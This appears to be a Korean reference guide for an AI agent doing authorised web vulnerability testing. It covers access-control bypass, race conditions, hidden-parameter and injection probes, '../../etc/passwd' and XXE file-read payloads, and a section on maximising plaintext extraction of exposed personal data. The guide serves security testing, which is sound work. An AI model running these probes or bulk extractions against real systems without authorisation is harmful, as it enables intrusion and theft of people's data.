# Vuln Hunting 참고

SKILL.md의 확장판. 각 절에서는 체크리스트 → 구체적 기법 → 증거 형태를 제시한다.

---

## 공통 준비: 「상태와 역할 도표」 그리기

어떤 기능을 공략하기 전에 먼저 이 그림을 그린다(스크립트 주석이나 fact의 detail에 적는다). **이 단계를 건너뛰면 무작정 찌르는 것이다**.

```
기능: <기능명, 예: 「프로필 수정」>
├─ 역할
│   ├─ 익명(인증 없음)
│   ├─ 일반 사용자(내 계정 A)
│   └─ 관리자(내 계정 B)
├─ 상태
│   ├─ 초기 / 승인 대기 / 게시됨 / 게시 중지
│   └─ …
├─ 단계
│   ├─ S1 업로드
│   ├─ S2 제출
│   ├─ S3 검토
│   └─ S4 게시
└─ 매개변수(각 항목 표시: 프런트엔드 노출 여부 / 프런트엔드 제어 가능 여부 / 백엔드 검증 여부)
   ├─ userId   ← URL/Body에 나타나며 프런트엔드에서 보이고 제어 가능
   ├─ role     ← **요청 본문에만 있고 UI에는 없음** ← 핵심
   └─ price    ← 프런트엔드에서 계산된 값 ← 핵심
```

**그림을 그린 후 물어야 할 세 가지 질문**:
1. 어떤 파라미터가 **인터페이스에서는 보이지 않지만** 요청에는 있는가? (→ 차원 4)
2. 어떤 단계를 **건너뛸 수 있는가**? (→ 차원 2)
3. 어떤 상태에서 **작업이 허용되어서는 안 되는가**? (→ 차원 3)

---

## 차원 1: 객체 치환(권한 우회)

### 체크리스트
- [ ] ID가 포함된 모든 파라미터(경로/body/query)
- [ ] 신원/역할을 식별하는 모든 필드(`uid` `user_id` `role` `is_admin` `dept_id` `tenant_id`)
- [ ] 모든 「객체 유형」 표시(`type` `kind` `object`)

### 수법

**수평적 권한 우회(자신의 두 객체)**
```bash
# 먼저 계정 A로 자신의 객체 id를 가져옴
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders" | python3 -m json.tool | head -40
# 그다음 id를 계정 A의 다른 객체로 변경
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders/OTHER_ID" | head -c 500
```
성공 기준: **해당 token에 속하지 않는 데이터가 반환됨**(403/404 빈 응답이 아님).

**수직적 권한 우회(역할 필드 변경)**
```bash
# 정상 요청 본문에는 role 필드가 있음 → admin으로 변경
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' \
  -d '{"nickname":"x","role":"admin","is_admin":true,"is_vip":1}' | head -c 500
```
**핵심**: **정상적인 요청 본문**을 확보해야 어떤 필드가 있는지 알 수 있다 → 먼저 기준 트래픽을 캡처한다(`traffic_search`).

**인증 누락**
```bash
# 인증 헤더를 완전히 제거
curl -s "https://t/api/user/info" | head -c 300
# 유효하지 않은 token 사용
curl -s -H "Authorization: Bearer invalid" "https://t/api/user/info" | head -c 300
```

**타입 혼동**
```bash
for v in 0 -1 999999999 abc null [] ""; do
  echo "--- $v ---"
  curl -s "https://t/api/order/$v" | head -c 200; echo
done
```

### 증거 형태
```
계정 A(uid=1001, 일반 사용자)가 자신의 token을 소지한 채,
GET /api/orders/2002(2002는 계정 A의 또 다른 객체에 속함)가 전체 주문 데이터를 반환했고,
반면 같은 인터페이스에서 계정 B의 객체 3003을 요청하면 403이 반환됩니다.
→ 수평적 권한 우회, 경계는 객체 소유권만 검증하고 token과의 바인딩 관계는 검증하지 않음
```
기록: A/B 두 uid, 두 객체 id, 두 요청의 응답 차이.

---

## 차원 2: 흐름 분해(단계 건너뛰기 / 후속 인터페이스 직접 호출)

### 체크리스트
- [ ] 기준 트래픽에서 **동일 기능의 여러 인터페이스**를 골라낸다
- [ ] 요청 순서대로 단계 S1→S2→S3를 나열한다
- [ ] 어떤 S 단계가 「제출 후 서버에서 자동으로 수행」되는지 찾아낸다

### 수법

**마지막 단계 직접 호출**
```bash
# 트래픽에서 확인: S1 POST /upload → S2 POST /order → S3 POST /order/confirm
# S3만 호출:
curl -s -X POST "https://t/api/order/confirm" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"orderId":1001}' | head -c 400
```

**검증 우회**（등록/인증/결제/심사/리스크 관리）
```bash
# 가입 절차에 이메일 인증 코드가 필요 → '비밀번호 설정' 단계를 직접 호출
curl -s -X POST "https://t/api/user/set-password" -H 'Content-Type: application/json' \
  -d '{"email":"a@b.c","password":"x"}' | head -c 400
```

**재전송（멱등성）**
```bash
# 동일 요청을 두 번 보내 중복 결제/중복 배송/중복 쿠폰 발급 여부 확인
# 응답을 이 의도 작업 디렉터리에 저장(플랫폼 규약: 중간 산출물은 /tmp에 남기지 않음)
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem1.txt
sleep 1
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem2.txt
```
그다음 `diff_responses`를 다시 호출한다（`file_a=redeem1.txt`、`file_b=redeem2.txt`）：
**구조적 차이가 없음 = 멱등**；값 차이가 있음（특히 수량/잔액/상태 유형 필드）= **중복 적용**.
`diff`로 바이트 단위 비교하지 말 것——응답의 타임스탬프/requestId는 매번 달라져서 "두 번 다름"으로 잘못 판단하게 된다.

### 증거 형태
```
정상 흐름: POST /api/order(orderId=1001, status=pending 반환)
→ POST /api/order/confirm(success 반환)
우회: 주문을 생성하지 않고 바로 POST /api/order/confirm {"orderId":1001} → success 반환
→ 백엔드에서 주문 존재 여부와 소유권을 검증하지 않으며, 사전 상태 검사가 누락됨
```

---

## 차원 3：상태 머신（비합법 전이 / 경쟁 상태）

### 체크리스트
- [ ] 대상 객체에 생명주기(상태 필드)가 있는가
- [ ] 각 상태에서 어떤 작업이 허용되는가
- [ ] 작업 간에 「사전 상태」 검증이 있는가

### 수법

**잘못된 상태 전이**
```bash
# 상태 머신: pending → paid → shipped → done
# 결제하지 않고 수령 확인
curl -s -X POST "https://t/api/order/1001/confirm-receipt" -H "Authorization: Bearer $TOKEN" | head -c 400
# 완료된 주문을 다시 취소
curl -s -X POST "https://t/api/order/1001/cancel" -H "Authorization: Bearer $TOKEN" | head -c 400
```

**경쟁 상태(2~5 동시 요청, 소규모)**
```python
# 레이스 컨디션 검증 스크립트 (이 의도 작업 디렉터리에 작성)
import concurrent.futures, requests, json, sys
URL = "https://t/api/coupon/redeem"
TOK = sys.argv[1] if len(sys.argv) > 1 else ""
H = {"Authorization": f"Bearer {TOK}", "Content-Type": "application/json"}
def hit(i):
    r = requests.post(URL, headers=H, json={"couponId": 9}, timeout=10)
    return i, r.status_code, r.text[:200]
with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    for i, code, body in ex.map(hit, range(5)):
        print(i, code, body)
```
**무엇을 볼까**: 여러 요청에서 **모두 success를 반환하는지**(= 유니크 제약/락 없음).
**먼저 제외**: 대상에 유니크 인덱스가 있거나(DB에서 확인) 멱등 키가 있음 → 이런 경쟁 상태는 대부분 악용할 수 없으므로 방향을 바꾼다.

**TOCTOU**(검사 후 사용): 먼저 잔액/권한을 조회한 뒤 실행하는데, 그 사이 상태가 변경된다.

### 증거 형태
```
POST /api/coupon/redeem {"couponId":9}에 동시에 5개 요청을 보내고,
응답 본문의 5개가 모두 {"success":true}이며, 쿠폰 액면가는 100위안이다.
한 번만 보낼 때 백엔드는 해당 쿠폰이 이미 사용 처리되었는지 검증한다 → 검증과 쓰기 사이에 원자성이 없음을 의미한다 (유니크 제약 없음, 락 없음),
5개 요청이 모두 사용 처리에 성공 → 초과 사용 처리.
```

---

## 차원 4: 데이터 경계(신뢰 경계 / 인젝션 / 2차 인젝션)

### 점검 목록
- [ ] 각 요청 매개변수의 **출처**: URL？Body？Header？Cookie？
- [ ] 어떤 매개변수가 **프런트엔드 JS에서 값이 할당되는지** (백엔드가 프런트엔드를 신뢰할 가능성을 의미)
- [ ] 어떤 매개변수가 **화면에서 보이지 않는지** (숨겨진 매개변수)
- [ ] 어떤 데이터가 **저장되는지** (댓글/닉네임/파일/메모) → 2차 주입 후보

### 수법

**숨겨진 매개변수 탐지**
```bash
# 기준 트래픽에서 정상 body를 얻고, 필드를 하나씩 추가하며 테스트
for f in role is_admin is_vip level price status user_id uid group_id; do
  printf "%-10s " "$f"
  curl -s -o /dev/null -w "%{http_code} " -X POST "https://t/api/user/update" \
    -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
    -d "{\"nickname\":\"t\",\"$f\":1}"
  echo
done
```
**판독**: 특정 필드가 200을 반환하고 **후속 상태가 실제로 변경되었을 때만** 인정한다(다른 계정/인터페이스로 확인).

**주입 지점 식별**
- 지점 탐색 우선순위: 오류 정보 → 매개변수 에코 → 불리언 차이(`and 1=1` vs `and 1=2` 응답 차이) → 시간 차이
- **사용하지 말 것**: `; DROP TABLE` 같은 파괴적 payload로 검증(플랫폼 차단 규칙을 위반하고 되돌릴 수 없음)
- **무해한** 차이형 payload로 제어 가능성을 증명

**2차 주입**
```bash
# 1) 저장: payload를 닉네임/댓글로 제출
curl -s -X POST "https://t/api/comment" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"content":"MARKER_TEST"}' | head -c 200
# 2) 트리거: 이 데이터를 렌더링/파싱하는 곳(관리자 백오피스 목록, 내보내기, 알림)을 찾기
#    → MARKER_TEST이 구문으로 해석되는지 관찰
```

### 증거 형태
```
POST /api/user/update 요청 본문에 {"role":"user"} 포함(UI에 이 필드 없음),
{"role":"admin"} 제출 후 200 반환, 그리고 계정 A로 다시 로그인한 후
GET /api/user/info가 {"role":"admin"} 반환 —— 백엔드가 프런트엔드에서 전달한 역할 필드를 그대로 신뢰함.
```

---

## 차원 5: 리소스 가정

### 체크리스트
- [ ] 「하나만 존재할 수 있는」 리소스가 있는가 (사용자 이름, 주문 번호, 쿠폰 코드, 초대 코드)
- [ ] 「한도」가 있는가 (일일 횟수, 할당량, 동시성 수, 길이)
- [ ] 「순서」가 있는가 (승인, 배포, 상품 등록)
- [ ] 「반드시 존재해야 하는」 선행 객체가 있는가

### 수법

**유일성 가정**
```python
# 동일 사용자명 동시 가입 / 동일 쿠폰 코드 동시 사용 / 동일 초대 코드 동시 수령
# 차원 3의 동시성 스크립트 템플릿 참조
```

**한도 우회**
```bash
# 1회 1개 → 일괄 시도
curl -s -X POST "https://t/api/claim" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"count":100}' | head -c 300
# 카운터가 프런트엔드에 있음 → 수령 API 직접 호출 시도(프런트엔드 카운트 우회)
```

**길이/크기 가정**
```bash
# 초장문 입력(1024/4096/65536)이 잘린 뒤 검증이 무효화되는지 확인
python3 -c "print('A'*70000)" > payload.txt
# 파일로 인자 전달:
curl -s -X POST "https://t/api/profile" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode "name@payload.txt" | head -c 300
```

### 증거 형태
```
POST /api/claim {"count":1} 한 번에 쿠폰 1장 수령;
POST /api/claim {"count":100} 200 반환 및 쿠폰 팩 100장 증가 ——
백엔드에서 1회 수령 수량에 대한 상한 검증이 없음(한도 가정 성립하지 않음).
```

---

## 차원 6: 오류 경로

### 체크리스트
- [ ] 각 인터페이스의 **유효하지 않은 입력** 응답
- [ ] 「존재하지 않음」과 「권한 없음」의 응답 차이
- [ ] 오류 응답 본문에 민감한 정보가 있는지

### 수법

**오류 정보 누출**
```bash
# 잘못된 타입 / 잘못된 형식 / 초장문 / 특수 문자
for v in "1" "'" "\"" "<script>" "../../etc/passwd" "-1" "1e999" "null"; do
  echo "--- $v ---"
  curl -s "https://t/api/item/$v" | head -c 200; echo
done
```
**무엇을 볼까**: 스택 trace, SQL 조각, 파일 경로, 내부망 주소, 키 조각, 프레임워크 버전 번호.

**존재 여부 열거**
```bash
# '존재하지 않음'과 '존재하지만 권한 없음' 두 응답 비교
# 두 응답 모두 현재 의도 작업 디렉터리에 저장(플랫폼 규칙: 중간 산출물은 /tmp에 두지 않음)
curl -s -i "https://t/api/user/999999" > user_999999.txt   # 존재하지 않음
curl -s -i "https://t/api/user/1001"  > user_1001.txt     # 타인의
```
다시 `diff_responses`를 호출합니다(`file_a=user_999999.txt`, `file_b=user_1001.txt` 전달):
**상태 코드가 다르거나 JSON 키 집합이 다르면 → 열거 가능**합니다. 도구는 타임스탬프/trace id 같은 노이즈를 걸러내고,
실제 구조적 차이만 남깁니다.
(도구의 `enumerable` 필드가 이 판단을 바로 제공하지만, **차이 자체는 취약점이 아닙니다**——"존재하지만 권한 없음" 응답 내용에 다른 사람의 데이터가 유출되지 않았는지 확인해야 합니다; 그때 비로소 권한 초과입니다.)

**실패 시 통과**
```python
# 사전 검증 실패 유도(예: 필드 누락/형식 오류) 후 이후 단계가 계속 실행되는지 확인
# 전형적 사례: 업로드 API의 파일 형식 검증은 실패했지만 파일은 이미 디스크에 저장됨
```

### 증거 형태
```
GET /api/item/abc(숫자 아닌 id)가 500을 반환하고, 응답 본문에
"SQLSTATE[42S02]: Base table or view not found: 1146 Table 'app.users' doesn't exist"
—— 오류 처리가 일관되지 않아 테이블 이름과 데이터베이스 유형이 외부에 노출됨.
```

---

## 차원 7: 조합

### 체크리스트
- [ ] 「수정 가능한 데이터」에 「권한/가격/상태를 결정하는 필드」가 있는가
- [ ] 「기록한」 내용이 「다른 곳」에서 파싱되는가
- [ ] 「업로드한」 파일이 「백엔드에서 파싱」되는가
- [ ] 「얻은 것」(token/ticket/임시 자격 증명)을 다른 곳에서 사용할 수 있는가

### 수법

**권한 상승 체인**
```bash
# 1) 저권한 계정이 변경 가능한 필드에 권한에 영향을 줄 수 있는 항목이 있는지
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' -d '{"dept_id":1,"is_manager":true}' | head -c 300
# 2) 다시 로그인해 새 권한을 받은 뒤 관리 API에 접근할 수 있는지 확인
curl -s -H "Authorization: Bearer $TOKEN_NEW" "https://t/api/admin/users" | head -c 300
```

**업로드 + 파싱**
```bash
# 업로드 후 백엔드가 파싱할까? SVG(내부 XXE) / 압축 파일(Zip Slip) / 이미지(ImageTragick) 시도
# 이름에 ../ 포함해 예상치 못한 경로에 떨어지는지 확인
curl -s -F "file=@payload.svg" "https://t/api/upload" -H "Authorization: Bearer $TOKEN" | head -c 300
```

**캐시 포이즈닝**
```bash
# 내용 변경 후 다른 계정/시크릿 창에서 여전히 이전 내용이 보이나?
# 응답 헤더의 cache 지시자 확인: X-Cache / Cache-Control / Age
curl -s -D - -o /dev/null "https://t/api/news/1" | grep -iE "cache|age|etag"
```

### 증거 형태
```
업로드 인터페이스가 SVG를 받아 그대로 저장함(응답 본문에 접근 가능한 URL /uploads/xxx.svg 반환);
해당 SVG에는 <!ENTITY xxe SYSTEM "file:///etc/passwd">가 포함되어 있고,
관리자가 백엔드의 「업로드 보기」 페이지에서 해당 파일을 렌더링할 때 엔티티 파싱이 트리거됨.
(검증에는 무해한 엔티티만 사용하고 실제 키 파일은 읽지 않음.)
```

---

## 증거 기록 템플릿(작성 시 이에 맞춰 구성)

**finding（확인됨）**：
```
【행동】정상 요청 vs 비정상 요청의 구체적 차이
【전제】계정 A(uid=?, 역할=?)/ 대상 id=? / 동시성 수=?
【재현】완전한 재현 가능 단계(명령 + 핵심 파라미터)
【영향】성공 후 발생한 일(누구의 데이터를 읽었는지 / 쿠폰이 몇 장 늘었는지 / 누구의 설정을 덮어썼는지)
【반증】신원/파라미터 순서/클라이언트를 바꿔도 여전히 성립
【무해성】과정에서 피해가 없었음을 증명
```

**fact(미확인)**:
```
【의심점】어느 인터페이스의 어떤 동작이 의심스러운지
【현상】무엇이 관찰됐는지(오류 차이/상태 코드 차이/응답 길이 차이)
【왜 미확인】어떤 조건이 부족한지 (X 계정 필요 / 특정 파라미터 미발견 / 경합 미재현)
【다음 단계】계획자가 확인을 위해 어떤 의도를 보낼 수 있는지
```

---

## 차원 8: 데이터 평면 최대화(비파괴적 데이터 추출, v0.4.34)

**이미 확인된 미인가/권한 초과로 읽을 수 있는 데이터**에 적용되는 엔드포인트(전형: 테스트 컨트롤러, 게이트웨이 화이트리스트 누락, 인증 불필요
목록/내보내기 인터페이스). 목표는 "한 건을 읽을 수 있다"가 아니라 **비즈니스를 파괴하지 않는 전제하에 영향력을
최대한 증명하는 것**이다——공식 검증이 보는 것은 레코드 규모, 필드 민감도, 하위 시스템 간 커버리지다.

### 점검 목록

1. **동일 프리픽스 형제 엔드포인트**: 동일 컨트롤러/프리픽스 하의 읽기 전용 엔드포인트를 하나씩 활성 여부 탐지(목록 list/page, 조회
   query/find/get, 내보내기 export/download/excel/pdf, 통계 stat/count, 사전 dict/type).
   활성 탐지와 데이터 추출 분리: 먼저 빈 본문/최소 파라미터로 상태 코드와 응답 형태를 보고, 그다음 파라미터를 보충해 전체를 가져온다.
2. **파라미터 면**: 페이지네이션(page/pageNo/pageSize/size/limit/offset), 시간 창(startDate/
   endDate/beginTime/endTime), 상태와 필터(status/type/orgId/deptId/keyword).
   파라미터를 바꿔 건수 변화를 비교하고, 진짜 전체 기준을 찾는다(많은 인터페이스가 기본적으로 첫 페이지/최근 하루만 반환).
3. **데이터 경계**: 단일 요청 건수 상한, 최대 페이지네이션 깊이, 전체 내보내기 지원 여부; 하위 시스템(동일 게이트웨이
   뒤의 다른 서비스 프리픽스)에 같은 누락 설정이 있는지.
4. **부작용 엔드포인트**: sendMsg/notify/push, clear-cache/refresh, delete/remove/cancel,
   pay/refund/confirm, update/edit/save, export-async 등은 **존재 여부만 검증하고 실행하지 않음**;
   보고서에는 "X 능력 면을 갖추고 있으며, 비즈니스 비파괴를 위해 실행하지 않음"이라고 쓴다.
5. **데이터 추출 규율**: 읽기 전용(GET/POST 조회 의미); 페이지네이션/배치 사이 sleep 0.3–1s; 단일 응답이 너무 클
   때 디스크에 저장하고 반복 재다운로드하지 않음; 전체 데이터는 본 의도 작업 디렉터리에 저장, 핵심 샘플은 `save_evidence` 등록
   (**평문 보존, 마스킹/비식별화 없음**——1자 측이 공식 검증에 제출).
6. **증명 구조**: 레코드 건수 + 필드 목록(어떤 PII/재무/자격 증명 필드인지) + 시간 커버리지 범위 +
   시스템 간/인터페이스 간 커버리지 + 기준선 대조(동일 서비스 실제 비즈니스 인터페이스는 401인데 해당 엔드포인트는 200).

### 안티패턴

- 1건만 가져오면 "무단 접근"이라고 보고함(영향 증명이 약해 등급이 올라가지 않음).
- 기본 파라미터로 한 페이지를 가져오고 "전체"라고 간주함(먼저 기본 페이지 크기와 총 건수 필드를 확인할 것).
- 내보내기/조회 계열 인터페이스에 쓰기 작업으로 "테스트"함(비즈니스를 망가뜨림, 레드라인).
- 데이터를 얻은 후 디스크에 저장하지 않고 앞의 몇 건만 evidence에 붙임(규모를 증명할 수 없음).

## 차원 9: 동족 전이(variant hunting, v0.4.35)

취약점 하나를 확인한 후 가장 효율적인 다음 단계는 새 목표로 바꾸는 것이 아니라 **동일한 메커니즘을 동족 자산에 복제하는 것**——
이것은 인간 연구자가 가장 많이 쓰는 "하나 깨면 전부 깨지는" 지렛대. sapper-v2의 증거는: 동족 정보 브로드캐스트가 하나의 돌파구를 30초 안에 여러 개의 병렬 검증 라인으로 만들 수 있다는 것.

### 점검 목록

1. **동일 제품/동일 버전/동일 프레임워크**: 지문 확인(footer/JS/header/오류 페이지/버전 번호), **작업
   범위 내**에서 동일 컴포넌트 전수 검색——동일 CMS의 다른 사이트, 동일 게이트웨이 뒤의 형제 마이크로서비스(mib-*),
   동일 테스트 컨트롤러 접두사, 동일 미들웨어(Nacos/Druid/Actuator/MinIO/Redis).
2. **동일 자산군**: 동일 루트 도메인/ICP/서브도메인 배치의 사이트; 동일 IP 대역 내 동일 포트·동일 banner의 서비스;
   동일 SSO/게이트웨이 아래의 서로 다른 업무 시스템.
3. **동일 메커니즘 변형**: 무단 읽기 → 형제 읽기 전용 엔드포인트/내보내기 인터페이스; IDOR → 인접 객체 id/배치 인터페이스;
   로그인 우회 → 동일 제품의 다른 로그인 진입점; 업로드 → 동일 프레임워크의 다른 업로드 지점.
4. **단서 재사용**: 이미 확인된 PoC, 경로, 파라미터, 자격 증명을 variant 의도의 summary에 적으면
   worker가 바로 가져다 검증하고 다시 탐색하지 않음.
5. **경계**: variant는 반드시 task_scope 내 자산에 고정해야 함; 도메인 간/고객 간 자산은 절대 건드리지 않음(권한 레드라인).

### 안티패턴

- 취약점 하나를 확인하자마자 새 목표로 바꿈(이미 구축한 지문과 경로 인지를 낭비).
- 동일 도메인만 검색하고 동일 제품은 검색하지 않음(동일 CMS의 다른 고객 사이트도 종종 똑같이 취약하지만 **반드시 본 작업 권한
  범위 내**여야 함).
- variant 의도에 "어떤 동일 메커니즘을 검증할지"를 명확히 쓰지 않으면 worker는 다시 맹목 검색만 할 수 있음.

## 플랫폼 도구 빠른 참조

| 시나리오 | 사용법 |
|---|---|
| 기준 트래픽 확보 | `traffic_search`(host 반드시 지정) → `traffic_get(id)`로 원문 확인 |
| 대용량 응답 | `traffic_blob(hash)`로 분할 조회 |
| 동시 실행 스크립트 | **현재 의도 작업 디렉터리**에 작성하고 `python3`로 실행, 동시성 2~5 |
| 파라미터 차이 대조 | 두 응답을 파일로 저장한 뒤 `diff_responses` 도구 사용(구조화 차분, 노이즈 자동 필터링; `diff`로 바이트 단위 비교 금지——타임스탬프가 다르면 "다름"이라고 보고됨) |
| 디렉터리/파라미터 열거 | `ffuf` / `feroxbuster` / `gobuster` |
| 엔드포인트 열거 | `katana`(경로 크롤링) |
| 미들웨어 프로토콜 | 호스트 환경 페이지 「미들웨어 프로토콜」 그룹(gmqtt/pika/pymongo/zeep/netmiko…) |